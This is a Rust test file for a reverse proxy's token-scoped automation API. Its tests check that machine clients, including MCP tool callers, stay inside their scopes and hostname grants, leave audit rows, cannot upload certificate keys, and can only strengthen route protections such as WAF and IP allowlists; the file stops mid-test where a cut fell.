// Copyright 2026 Rwx-G (Lorica)
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
// http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

//! The write surface (Story 11.2), through the real automation router:
//! the scope each write sits behind, the management row and the request
//! row every write lands, the grant bounding what a write targets, the
//! fields a token may only strengthen, and the previews.

use crate::automation::test_support::{
    a_node_with_something_to_read, a_node_with_something_to_write, allowlisted_settings,
    an_environment_owning, assert_forbidden_naming, assert_no_secret_field_name, audit_rows_under,
    automation_audit_rows, automation_call, automation_send, canonical_now, data_keys, mcp_call,
    mint_automation, WriteFixture, WRITE_TOKEN_NAME,
};
use crate::server::AppState;
use crate::tests::{body_json, parse_data, send, TEST_CERT_RSA_PEM, TEST_KEY_RSA_PEM};
use axum::body::Body;
use axum::http::{Request, StatusCode};
use std::sync::Arc;
use std::time::Instant;
use tower::ServiceExt;

#[tokio::test]
async fn an_automation_write_path_needs_its_own_scope_and_no_other() {
    let f = a_node_with_something_to_write().await;

    for (method, path, scope) in crate::automation::scope::WRITE_SURFACE {
        let body = (*method != "DELETE").then(|| serde_json::json!({}));
        let only_this = mint_automation(
            &f.state,
            "narrow",
            vec![*scope],
            &["*.write.example.com"],
            chrono::Utc::now() + chrono::Duration::days(30),
            None,
        )
        .await;
        let response = automation_call(
            &f.state,
            method,
            path,
            &format!("Bearer {only_this}"),
            body.clone(),
        )
        .await;
        // Past the gate the handler answers for itself (a 404 for the
        // placeholder id, a 422 for the empty body); what the gate must
        // not do is refuse the token that carries exactly this grant.
        assert!(
            response.status() != StatusCode::FORBIDDEN
                && response.status() != StatusCode::UNAUTHORIZED,
            "{method} {path} answered {} to a token carrying {scope:?}",
            response.status()
        );

        // The same path, a token holding every OTHER grant there is:
        // every read scope and the environment write included.
        let everything_else: Vec<lorica_config::models::AutomationScope> =
            lorica_config::models::AutomationScope::ALL
                .iter()
                .copied()
                .filter(|held| held != scope)
                .collect();
        let wide = mint_automation(
            &f.state,
            "wide",
            everything_else,
            &["*.write.example.com"],
            chrono::Utc::now() + chrono::Duration::days(30),
            None,
        )
        .await;
        let response =
            automation_call(&f.state, method, path, &format!("Bearer {wide}"), body).await;
        assert_eq!(response.status(), StatusCode::FORBIDDEN, "{method} {path}");
    }
}

#[tokio::test]
async fn iv1_a_route_created_through_the_automation_plane_is_the_dashboards_route_byte_for_byte() {
    // Story 11.2 IV1: the same body through the two doors lands the
    // same stored row, byte for byte in the canonical encoding once
    // the two things a fresh row cannot share, its id and its clock,
    // are set equal. That holds only because the automation handler
    // runs the management handler's own body.
    let f = a_node_with_something_to_write().await;
    let body = serde_json::json!({
        "hostname": "app.write.example.com",
        "path_prefix": "/app",
        "backend_ids": [f.backend_id],
        "certificate_id": f.certificate_id,
        "load_balancing": "random",
        "waf_enabled": true,
        "waf_mode": "blocking",
        "force_https": true,
        "connect_timeout_s": 7,
        "group_name": "prod",
        "hostname_aliases": ["app-alias.write.example.com"],
        "access_log_enabled": false,
    });

    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(body.clone()),
    )
    .await;
    assert_eq!(response.status(), StatusCode::CREATED);
    let automation_view = parse_data(response).await;
    assert_no_secret_field_name(&automation_view, "POST /automation/v1/routes");
    let automation_id = automation_view["id"]
        .as_str()
        .expect("route id")
        .to_string();
    let through_automation = canonical_now(&f.state).await;

    // The hostname can be held once, so the automation row makes room
    // for the dashboard's; the rest of the store is untouched.
    {
        let store = f.state.store.lock().await;
        store
            .delete_route(&automation_id)
            .expect("test setup: the row leaves");
    }

    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        "/api/v1/routes",
        &f.admin,
        Some(body),
    )
    .await;
    assert_eq!(response.status(), StatusCode::CREATED);
    let dashboard_view = parse_data(response).await;
    let dashboard_id = dashboard_view["id"].as_str().expect("route id").to_string();
    let mut through_dashboard = canonical_now(&f.state).await;

    let automation_route = through_automation
        .routes
        .iter()
        .find(|route| route.id == automation_id)
        .expect("the automation row is in the canonical config");
    for route in &mut through_dashboard.routes {
        if route.id == dashboard_id {
            route.id = automation_id.clone();
            route.created_at = automation_route.created_at;
            route.updated_at = automation_route.updated_at;
        }
    }
    for link in &mut through_dashboard.route_backends {
        if link.route_id == dashboard_id {
            link.route_id = automation_id.clone();
        }
    }
    // No Basic-auth password rides in the body: an automation token may
    // not send one (`WITHHELD_ROUTE_FIELDS`), so both rows carry the
    // username and no hash, and compare with nothing set equal.
    assert_eq!(
        lorica_config::canonical::encode_canonical(&through_automation).expect("encodes"),
        lorica_config::canonical::encode_canonical(&through_dashboard).expect("encodes"),
        "the route the automation plane wrote and the route the dashboard wrote differ"
    );

    // And the two answers agree to the same extent.
    let strip = |mut view: serde_json::Value| {
        let object = view.as_object_mut().expect("a route view is an object");
        for volatile in ["id", "created_at", "updated_at"] {
            object.remove(volatile);
        }
        view
    };
    assert_eq!(strip(automation_view), strip(dashboard_view));
}

#[tokio::test]
async fn iv2_a_refusal_by_the_management_validators_arrives_unchanged_and_writes_nothing() {
    // Story 11.2 IV2, both halves: the field-level error is the
    // management handler's own, byte for byte, and the store is the
    // store it was before.
    let f = a_node_with_something_to_write().await;
    let before = canonical_now(&f.state).await;
    let before_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");

    let refused_by_a_validator = serde_json::json!({
        "hostname": "bad.write.example.com",
        "backend_ids": [f.backend_id],
        "connect_timeout_s": 0,
    });
    let through_automation = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(refused_by_a_validator.clone()),
    )
    .await;
    let through_dashboard = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        "/api/v1/routes",
        &f.admin,
        Some(refused_by_a_validator),
    )
    .await;
    assert_eq!(through_automation.status(), StatusCode::BAD_REQUEST);
    assert_eq!(through_automation.status(), through_dashboard.status());
    let automation_error = body_json(through_automation).await;
    let dashboard_error = body_json(through_dashboard).await;
    assert_eq!(automation_error, dashboard_error);
    assert!(
        automation_error["error"]["message"]
            .as_str()
            .is_some_and(|message| message.contains("connect_timeout_s")),
        "{automation_error}"
    );

    // The rule the management plane owns on input, refused the same
    // way (422) and with the same words.
    let claims_the_mark = serde_json::json!({
        "hostname": "marked.write.example.com",
        "managed_by": { "kind": "automation", "environment": "pr-42" },
    });
    let through_automation = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(claims_the_mark.clone()),
    )
    .await;
    assert_eq!(
        through_automation.status(),
        StatusCode::UNPROCESSABLE_ENTITY
    );
    let through_dashboard = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        "/api/v1/routes",
        &f.admin,
        Some(claims_the_mark),
    )
    .await;
    assert_eq!(
        body_json(through_automation).await,
        body_json(through_dashboard).await
    );

    // And this plane's own refusal, the grant, before the handler runs.
    let outside_the_grant = serde_json::json!({
        "hostname": "www.example.com",
        "backend_ids": [f.backend_id],
    });
    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(outside_the_grant),
    )
    .await;
    assert_eq!(response.status(), StatusCode::FORBIDDEN);
    let refusal = body_json(response).await;
    assert!(
        refusal["error"]["message"]
            .as_str()
            .is_some_and(|message| message.contains("allowed_hostnames")),
        "{refusal}"
    );
    let aliased_outside = serde_json::json!({
        "hostname": "ok.write.example.com",
        "hostname_aliases": ["www.example.com"],
    });
    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(aliased_outside),
    )
    .await;
    assert_eq!(response.status(), StatusCode::FORBIDDEN);

    let after = canonical_now(&f.state).await;
    let after_bytes = lorica_config::canonical::encode_canonical(&after).expect("encodes");
    assert_eq!(
        before_bytes, after_bytes,
        "a refused write changed the store"
    );
    assert_eq!(after.routes.len(), 0);
}

#[tokio::test]
async fn a_write_through_the_automation_plane_lands_the_management_row_and_the_request_row() {
    // Two layers, two rows, and the management one names the token
    // the way the environment rows do, so one audit filter finds every
    // machine-driven change whatever resource it touched.
    let f = a_node_with_something_to_write().await;
    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/backends",
        &f.bearer,
        Some(serde_json::json!({ "address": "10.0.0.11:8080", "name": "audited" })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::CREATED);
    let view = parse_data(response).await;
    assert_no_secret_field_name(&view, "POST /automation/v1/backends");
    let backend_id = view["id"].as_str().expect("backend id").to_string();

    let management_rows = audit_rows_under(&f.state, "backend.").await;
    let created = management_rows
        .iter()
        .find(|row| row.action == "backend.create" && row.target_id == backend_id)
        .expect("the management-side row the handler writes");
    assert_eq!(created.operator_role, "automation");
    assert_eq!(
        created.operator_username,
        format!("{WRITE_TOKEN_NAME} ({})", f.public_id)
    );

    let request_rows = audit_rows_under(&f.state, "automation.request.").await;
    assert!(
        request_rows.iter().any(|row| {
            row.action == "automation.request.ok"
                && row.target_id == "POST /automation/v1/backends"
                && row.operator_username == format!("{WRITE_TOKEN_NAME} ({})", f.public_id)
        }),
        "{request_rows:?}"
    );
}

#[tokio::test]
async fn a_row_an_environment_owns_is_refused_through_the_automation_plane_as_on_the_management_one(
) {
    // The 409 is the management handler's own check, reached through
    // the same function, so it needs no second copy here to hold.
    let f = a_node_with_something_to_write().await;
    let mark = Some(lorica_config::models::ManagedBy::Automation {
        environment: "pr-42".to_string(),
    });

    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "owned.write.example.com",
            "backend_ids": [f.backend_id],
        })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::CREATED);
    let route_id = parse_data(response).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    {
        let store = f.state.store.lock().await;
        let mut route = store
            .get_route(&route_id)
            .expect("store")
            .expect("the route exists");
        route.managed_by = mark.clone();
        store.update_route(&route).expect("the mark lands");
        let mut backend = store
            .get_backend(&f.backend_id)
            .expect("store")
            .expect("the backend exists");
        backend.managed_by = mark;
        store.update_backend(&backend).expect("the mark lands");
    }

    for (method, path, body) in [
        (
            "PUT",
            format!("/automation/v1/routes/{route_id}"),
            Some(serde_json::json!({ "waf_enabled": true })),
        ),
        (
            "PUT",
            format!("/automation/v1/routes/{route_id}/certificate"),
            Some(serde_json::json!({ "certificate_id": f.certificate_id })),
        ),
        (
            "PUT",
            format!("/automation/v1/backends/{}", f.backend_id),
            Some(serde_json::json!({ "name": "renamed" })),
        ),
        (
            "DELETE",
            format!("/automation/v1/backends/{}", f.backend_id),
            None,
        ),
    ] {
        let response = automation_call(&f.state, method, &path, &f.bearer, body).await;
        assert_eq!(response.status(), StatusCode::CONFLICT, "{method} {path}");
        let refusal = body_json(response).await;
        assert!(
            refusal["error"]["message"]
                .as_str()
                .is_some_and(|message| message.contains("pr-42")),
            "{refusal}"
        );
    }

    // A managed route is deletable, there and therefore here: the
    // environment goes with it.
    let response = automation_call(
        &f.state,
        "DELETE",
        &format!("/automation/v1/routes/{route_id}"),
        &f.bearer,
        None,
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
}

#[tokio::test]
async fn the_backend_grant_bounds_what_a_backend_write_may_point_at() {
    let f = a_node_with_something_to_write().await;
    let before = canonical_now(&f.state).await.backends.len();

    for (address, expected) in [
        ("192.0.2.10:8080", StatusCode::FORBIDDEN),
        (
            "db01.internal.example.org:5432",
            StatusCode::UNPROCESSABLE_ENTITY,
        ),
        ("10.0.0.12:0", StatusCode::UNPROCESSABLE_ENTITY),
    ] {
        let response = automation_call(
            &f.state,
            "POST",
            "/automation/v1/backends",
            &f.bearer,
            Some(serde_json::json!({ "address": address })),
        )
        .await;
        assert_eq!(response.status(), expected, "{address}");
    }
    assert_eq!(canonical_now(&f.state).await.backends.len(), before);

    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/backends",
        &f.bearer,
        Some(serde_json::json!({ "address": "10.0.0.12:8080", "name": "granted" })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::CREATED);
    let backend_id = parse_data(response).await["id"]
        .as_str()
        .expect("backend id")
        .to_string();

    // An update names an address or does not; only one it names is
    // weighed against the grant.
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/backends/{backend_id}"),
        &f.bearer,
        Some(serde_json::json!({ "address": "192.0.2.10:8080" })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::FORBIDDEN);
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/backends/{backend_id}"),
        &f.bearer,
        Some(serde_json::json!({ "name": "renamed", "weight": 7 })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    let view = parse_data(response).await;
    assert_eq!(view["name"], "renamed");
    assert_eq!(view["weight"], 7);
    assert_eq!(view["address"], "10.0.0.12:8080");
}

#[tokio::test]
async fn a_certificate_is_bound_and_renewed_through_the_plane_and_never_uploaded() {
    // Story 11.2 AC #6 through the whole stack.
    let f = a_node_with_something_to_write().await;
    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "bound.write.example.com",
            "backend_ids": [f.backend_id],
            "force_https": true,
        })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::CREATED);
    let route_id = parse_data(response).await["id"]
        .as_str()
        .expect("route id")
        .to_string();

    // Bind: the id and nothing else.
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/routes/{route_id}/certificate"),
        &f.bearer,
        Some(serde_json::json!({ "certificate_id": f.certificate_id })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    let view = parse_data(response).await;
    assert_no_secret_field_name(&view, "PUT /automation/v1/routes/{id}/certificate");
    assert_eq!(view["certificate_id"], f.certificate_id);
    {
        let store = f.state.store.lock().await;
        let route = store
            .get_route(&route_id)
            .expect("store")
            .expect("the route");
        assert_eq!(
            route.certificate_id.as_deref(),
            Some(f.certificate_id.as_str())
        );
        assert!(route.force_https);
    }

    // A body that carries anything beside the id is refused before any
    // handler runs, key material first among them.
    for body in [
        serde_json::json!({ "certificate_id": f.certificate_id, "key_pem": "-----BEGIN PRIVATE KEY-----" }),
        serde_json::json!({ "certificate_id": f.certificate_id, "cert_pem": TEST_CERT_RSA_PEM }),
        serde_json::json!({ "certificate": f.certificate_id }),
    ] {
        let response = automation_call(
            &f.state,
            "PUT",
            &format!("/automation/v1/routes/{route_id}/certificate"),
            &f.bearer,
            Some(body),
        )
        .await;
        assert_eq!(response.status(), StatusCode::UNPROCESSABLE_ENTITY);
    }

    // Unbind, as the management path reads the empty string.
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/routes/{route_id}/certificate"),
        &f.bearer,
        Some(serde_json::json!({ "certificate_id": "" })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    {
        let store = f.state.store.lock().await;
        let route = store
            .get_route(&route_id)
            .expect("store")
            .expect("the route");
        assert_eq!(route.certificate_id, None);
        assert!(!route.force_https);
    }

    // Renew: an uploaded certificate has nothing to renew against, and
    // the refusal is the management handler's own.
    let response = automation_call(
        &f.state,
        "POST",
        &format!("/automation/v1/certificates/{}/renew", f.certificate_id),
        &f.bearer,
        None,
    )
    .await;
    assert_eq!(response.status(), StatusCode::BAD_REQUEST);
    let refusal = body_json(response).await;
    assert!(
        refusal["error"]["message"]
            .as_str()
            .is_some_and(|message| message.contains("ACME")),
        "{refusal}"
    );
    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/certificates/no-such-certificate/renew",
        &f.bearer,
        None,
    )
    .await;
    assert_eq!(response.status(), StatusCode::NOT_FOUND);

    // Upload, replace, generate: undeclared for every token, this one
    // carrying every scope included.
    let pem_body = serde_json::json!({
        "domain": "smuggled.write.example.com",
        "cert_pem": TEST_CERT_RSA_PEM,
        "key_pem": TEST_KEY_RSA_PEM,
    });
    for (method, path) in [
        ("POST", "/automation/v1/certificates".to_string()),
        (
            "POST",
            "/automation/v1/certificates/self-signed".to_string(),
        ),
        (
            "PUT",
            format!("/automation/v1/certificates/{}", f.certificate_id),
        ),
    ] {
        let response =
            automation_call(&f.state, method, &path, &f.bearer, Some(pem_body.clone())).await;
        assert_eq!(response.status(), StatusCode::FORBIDDEN, "{method} {path}");
    }
    let certificates = canonical_now(&f.state).await.certificates;
    assert_eq!(certificates.len(), 1);
    assert_eq!(certificates[0].id, f.certificate_id);
}

#[tokio::test]
async fn the_row_cap_on_an_automation_collection_is_the_servers() {
    // A caller asking for everything gets the window. The ceiling is
    // not a default the query string can raise.
    let (state, _token, _route_id) = a_node_with_something_to_read().await;
    let over_the_cap = crate::automation::AUTOMATION_READ_MAX_ROWS + 25;
    for n in 0..over_the_cap as u64 {
        state.log_buffer.push(crate::logs::LogEntry {
            id: 0,
            timestamp: chrono::Utc::now().to_rfc3339(),
            method: "GET".to_string(),
            path: format!("/bulk/{n}"),
            host: "read.example.com".to_string(),
            status: 200,
            latency_ms: 1,
            backend: "10.0.0.10:8080".to_string(),
            error: None,
            client_ip: "192.0.2.10".to_string(),
            is_xff: false,
            xff_proxy_ip: String::new(),
            source: String::new(),
            request_id: format!("bulk-{n}"),
        });
    }
    let token = mint_automation(
        &state,
        "log-reader",
        vec![lorica_config::models::AutomationScope::LogsRead],
        &["*.read.example.com"],
        chrono::Utc::now() + chrono::Duration::days(30),
        None,
    )
    .await;
    let bearer = format!("Bearer {token}");

    let body = body_json(
        automation_send(
            &state,
            "/automation/v1/logs?limit=100000",
            Some(&bearer),
            None,
        )
        .await,
    )
    .await;
    assert_eq!(
        body["data"]["page"]["limit"],
        crate::automation::AUTOMATION_READ_MAX_ROWS
    );
    assert_eq!(
        body["data"]["items"].as_array().map(Vec::len),
        Some(crate::automation::AUTOMATION_READ_MAX_ROWS)
    );
    assert_eq!(body["data"]["page"]["has_more"], true);

    // And the default, for a caller that names nothing.
    let body =
        body_json(automation_send(&state, "/automation/v1/logs", Some(&bearer), None).await).await;
    assert_eq!(
        body["data"]["page"]["limit"],
        crate::automation::AUTOMATION_READ_DEFAULT_ROWS
    );
    assert_eq!(body["data"]["page"]["offset"], 0);
    assert_eq!(body["data"]["page"]["has_more"], true);
}

// ---- Pre-merge audit: protection fields move in the safe direction only ----

#[tokio::test]
async fn a_token_strengthens_a_protection_through_the_plane_and_never_weakens_one() {
    // The maintainer's decision of 2026-09-30, end to end: the rule runs
    // in the guard on the stored row, the apply and the preview alike,
    // and a refusal changes nothing.
    let f = a_node_with_something_to_write().await;
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "safe.write.example.com",
            "ip_allowlist": ["10.0.0.0/8"],
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    let route_path = format!("/automation/v1/routes/{route_id}");

    for body in [
        serde_json::json!({ "waf_enabled": true }),
        serde_json::json!({ "ip_allowlist": ["10.1.0.0/16"] }),
    ] {
        let response =
            automation_call(&f.state, "PUT", &route_path, &f.bearer, Some(body.clone())).await;
        assert_eq!(response.status(), StatusCode::OK, "{body}");
    }

    let before = canonical_now(&f.state).await;
    let before_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");
    for (body, field) in [
        (serde_json::json!({ "waf_enabled": false }), "waf_enabled"),
        (serde_json::json!({ "ip_allowlist": [] }), "ip_allowlist"),
        (
            serde_json::json!({ "ip_allowlist": ["10.0.0.0/8"] }),
            "ip_allowlist",
        ),
    ] {
        for suffix in ["", "?dry_run=true"] {
            let response = automation_call(
                &f.state,
                "PUT",
                &format!("{route_path}{suffix}"),
                &f.bearer,
                Some(body.clone()),
            )
            .await;
            assert_forbidden_naming(response, field, &format!("{body}{suffix}")).await;
        }
    }
    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "password.write.example.com",
            "basic_auth_username": "user01",
            "basic_auth_password": "chosen-by-a-model",
        })),
    )
    .await;
    assert_forbidden_naming(response, "basic_auth_password", "POST with a password").await;
    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/backends",
        &f.bearer,
        Some(serde_json::json!({
            "address": "10.0.0.11:8443",
            "tls_upstream": true,
            "tls_skip_verify": true,
        })),
    )
    .await;
    assert_forbidden_naming(response, "tls_skip_verify", "an unverified backend").await;
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/backends/{}", f.backend_id),
        &f.bearer,
        Some(serde_json::json!({ "tls_upstream": true, "tls_skip_verify": true })),
    )
    .await;
    assert_forbidden_naming(response, "tls_skip_verify", "verification switched off").await;
    let after = canonical_now(&f.state).await;
    assert_eq!(
        before_bytes,
        lorica_config::canonical::encode_canonical(&after).expect("encodes"),
        "a refused weakening changed the store"
    );

    // The management plane is not held to any of it.
    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "PUT",
        &format!("/api/v1/routes/{route_id}"),
        &f.admin,
        Some(serde_json::json!({ "waf_enabled": false, "ip_allowlist": [] })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
}

#[tokio::test]
async fn a_token_switches_case_insensitive_paths_on_and_never_off_over_rest_or_mcp() {
    let f = a_node_with_something_to_write().await;
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({ "hostname": "case.write.example.com" })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let created = parse_data(created).await;
    assert_eq!(created["case_insensitive_paths"], serde_json::json!(false));
    let route_id = created["id"].as_str().expect("route id").to_string();
    let route_path = format!("/automation/v1/routes/{route_id}");

    let switched_on = automation_call(
        &f.state,
        "PUT",
        &route_path,
        &f.bearer,
        Some(serde_json::json!({ "case_insensitive_paths": true })),
    )
    .await;
    assert_eq!(switched_on.status(), StatusCode::OK);
    assert_eq!(
        parse_data(switched_on).await["case_insensitive_paths"],
        serde_json::json!(true)
    );

    let before = canonical_now(&f.state).await;
    let before_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");
    let off = serde_json::json!({ "case_insensitive_paths": false });
    for suffix in ["", "?dry_run=true"] {
        let response = automation_call(
            &f.state,
            "PUT",
            &format!("{route_path}{suffix}"),
            &f.bearer,
            Some(off.clone()),
        )
        .await;
        assert_forbidden_naming(response, "case_insensitive_paths", suffix).await;
    }
    for tool in ["lorica_route_update", "lorica_route_update_preview"] {
        let refused = mcp_call(
            &f.state,
            &f.mcp_bearer,
            tool,
            serde_json::json!({ "id": route_id, "route": off.clone() }),
        )
        .await;
        assert_eq!(
            refused["result"]["isError"],
            serde_json::json!(true),
            "{refused}"
        );
        let text = refused["result"]["content"][0]["text"]
            .as_str()
            .unwrap_or_default()
            .to_string();
        assert!(text.contains("HTTP 403"), "{tool}: {text}");
        assert!(text.contains("case_insensitive_paths"), "{tool}: {text}");
    }
    let after = canonical_now(&f.state).await;
    assert_eq!(
        before_bytes,
        lorica_config::canonical::encode_canonical(&after).expect("encodes"),
        "a refused switch-off changed the store"
    );

    // The dashboard is not held to it.
    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "PUT",
        &format!("/api/v1/routes/{route_id}"),
        &f.admin,
        Some(off),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    assert_eq!(
        parse_data(response).await["case_insensitive_paths"],
        serde_json::json!(false)
    );
}

#[tokio::test]
async fn route_compression_settings_are_answered_back_and_held_to_their_ranges_on_both_planes() {
    let f = a_node_with_something_to_write().await;
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "zip.write.example.com",
            "compression_enabled": true,
            "compression_encodings": ["zstd", "gzip"],
            "compression_zstd_level": 19,
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let created = parse_data(created).await;
    assert_eq!(
        created["compression_encodings"],
        serde_json::json!(["zstd", "gzip"])
    );
    assert_eq!(created["compression_zstd_level"], serde_json::json!(19));
    assert_eq!(created["compression_gzip_level"], serde_json::json!(6));
    assert_eq!(created["compression_brotli_level"], serde_json::json!(6));
    let route_id = created["id"].as_str().expect("route id").to_string();

    let before = canonical_now(&f.state).await;
    let before_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");
    for refused in [
        serde_json::json!({ "compression_gzip_level": 10 }),
        serde_json::json!({ "compression_brotli_level": 0 }),
        serde_json::json!({ "compression_zstd_level": 20 }),
        serde_json::json!({ "compression_encodings": [] }),
        serde_json::json!({ "compression_encodings": ["br", "br"] }),
    ] {
        let response = automation_call(
            &f.state,
            "PUT",
            &format!("/automation/v1/routes/{route_id}"),
            &f.bearer,
            Some(refused.clone()),
        )
        .await;
        assert_eq!(
            response.status(),
            StatusCode::UNPROCESSABLE_ENTITY,
            "automation: {refused}"
        );
        let response = send(
            &f.state,
            &f.session_store,
            &f.rate_limiter,
            "PUT",
            &format!("/api/v1/routes/{route_id}"),
            &f.admin,
            Some(refused.clone()),
        )
        .await;
        assert_eq!(
            response.status(),
            StatusCode::UNPROCESSABLE_ENTITY,
            "management: {refused}"
        );
    }
    let unknown = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "PUT",
        &format!("/api/v1/routes/{route_id}"),
        &f.admin,
        Some(serde_json::json!({ "compression_encodings": ["deflate"] })),
    )
    .await;
    assert!(unknown.status().is_client_error(), "{}", unknown.status());
    let after = canonical_now(&f.state).await;
    assert_eq!(
        before_bytes,
        lorica_config::canonical::encode_canonical(&after).expect("encodes"),
        "a refused setting changed the store"
    );

    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "PUT",
        &format!("/api/v1/routes/{route_id}"),
        &f.admin,
        Some(serde_json::json!({ "compression_gzip_level": 1, "compression_encodings": ["br"] })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    let updated = parse_data(response).await;
    assert_eq!(updated["compression_gzip_level"], serde_json::json!(1));
    assert_eq!(updated["compression_encodings"], serde_json::json!(["br"]));
    assert_eq!(
        updated["compression_zstd_level"],
        serde_json::json!(19),
        "a patch leaves the fields it does not name"
    );
}

/// An operator route on `hostname` through the management API, with
/// `protections` merged into its body; its id.
async fn an_operator_route(
    f: &WriteFixture,
    hostname: &str,
    protections: serde_json::Value,
) -> String {
    let mut body = serde_json::json!({ "hostname": hostname });
    if let (Some(body), Some(protections)) = (body.as_object_mut(), protections.as_object()) {
        body.extend(protections.clone());
    }
    let created = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        "/api/v1/routes",
        &f.admin,
        Some(body),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED, "{hostname}");
    parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string()
}

/// A token route write refused for taking a host over weaker: a 403
/// naming `field` and the displaced route's id, echoing none of the
/// displaced route's values, and nothing written.
async fn assert_displacement_refused(
    f: &WriteFixture,
    method: &str,
    path: &str,
    body: serde_json::Value,
    field: &str,
    displaced: &str,
    withheld: &str,
) {
    let before = lorica_config::canonical::encode_canonical(&canonical_now(&f.state).await)
        .expect("encodes");
    for suffix in ["", "?dry_run=true"] {
        let response = automation_call(
            &f.state,
            method,
            &format!("{path}{suffix}"),
            &f.bearer,
            Some(body.clone()),
        )
        .await;
        assert_eq!(response.status(), StatusCode::FORBIDDEN, "{body}{suffix}");
        let refusal = body_json(response).await;
        let message = refusal["error"]["message"].as_str().unwrap_or_default();
        assert!(
            message.contains(&format!("{field}: route `{displaced}` serves")),
            "{body}{suffix}: {refusal}"
        );
        assert!(!message.contains(withheld), "{body}{suffix}: {refusal}");
    }
    let after = lorica_config::canonical::encode_canonical(&canonical_now(&f.state).await)
        .expect("encodes");
    assert_eq!(before, after, "a refused takeover changed the store");
}

#[tokio::test]
async fn an_exact_host_under_a_protected_wildcard_takes_it_over_only_as_strong() {
    // Security audit M1: hostnames are unique by exact string, and the
    // proxy picks an exact name before any wildcard, so a token's route
    // on `app.write.example.com` took that host from an operator's
    // `*.write.example.com` and every protection set there with it.
    let f = a_node_with_something_to_write().await;
    let wildcard = an_operator_route(
        &f,
        "*.write.example.com",
        serde_json::json!({ "ip_allowlist": ["10.0.0.0/8"], "waf_enabled": true }),
    )
    .await;

    assert_displacement_refused(
        &f,
        "POST",
        "/automation/v1/routes",
        serde_json::json!({ "hostname": "app.write.example.com" }),
        "ip_allowlist",
        &wildcard,
        "10.0.0.0",
    )
    .await;
    assert_displacement_refused(
        &f,
        "POST",
        "/automation/v1/routes",
        serde_json::json!({
            "hostname": "app.write.example.com",
            "ip_allowlist": ["10.1.0.0/16"],
        }),
        "waf_enabled",
        &wildcard,
        "10.0.0.0",
    )
    .await;

    // As strong, and stronger, it lands.
    for (hostname, allowlist) in [
        ("same.write.example.com", "10.0.0.0/8"),
        ("narrower.write.example.com", "10.1.0.0/16"),
    ] {
        let created = automation_call(
            &f.state,
            "POST",
            "/automation/v1/routes",
            &f.bearer,
            Some(serde_json::json!({
                "hostname": hostname,
                "ip_allowlist": [allowlist],
                "waf_enabled": true,
            })),
        )
        .await;
        assert_eq!(created.status(), StatusCode::CREATED, "{hostname}");
    }
}

#[tokio::test]
async fn a_name_another_route_holds_is_refused_without_that_routes_id() {
    // The store's uniqueness message names the holding route by id; a
    // token whose name collides with an alias on a route outside its
    // grant learns that the name is taken, and nothing of which row.
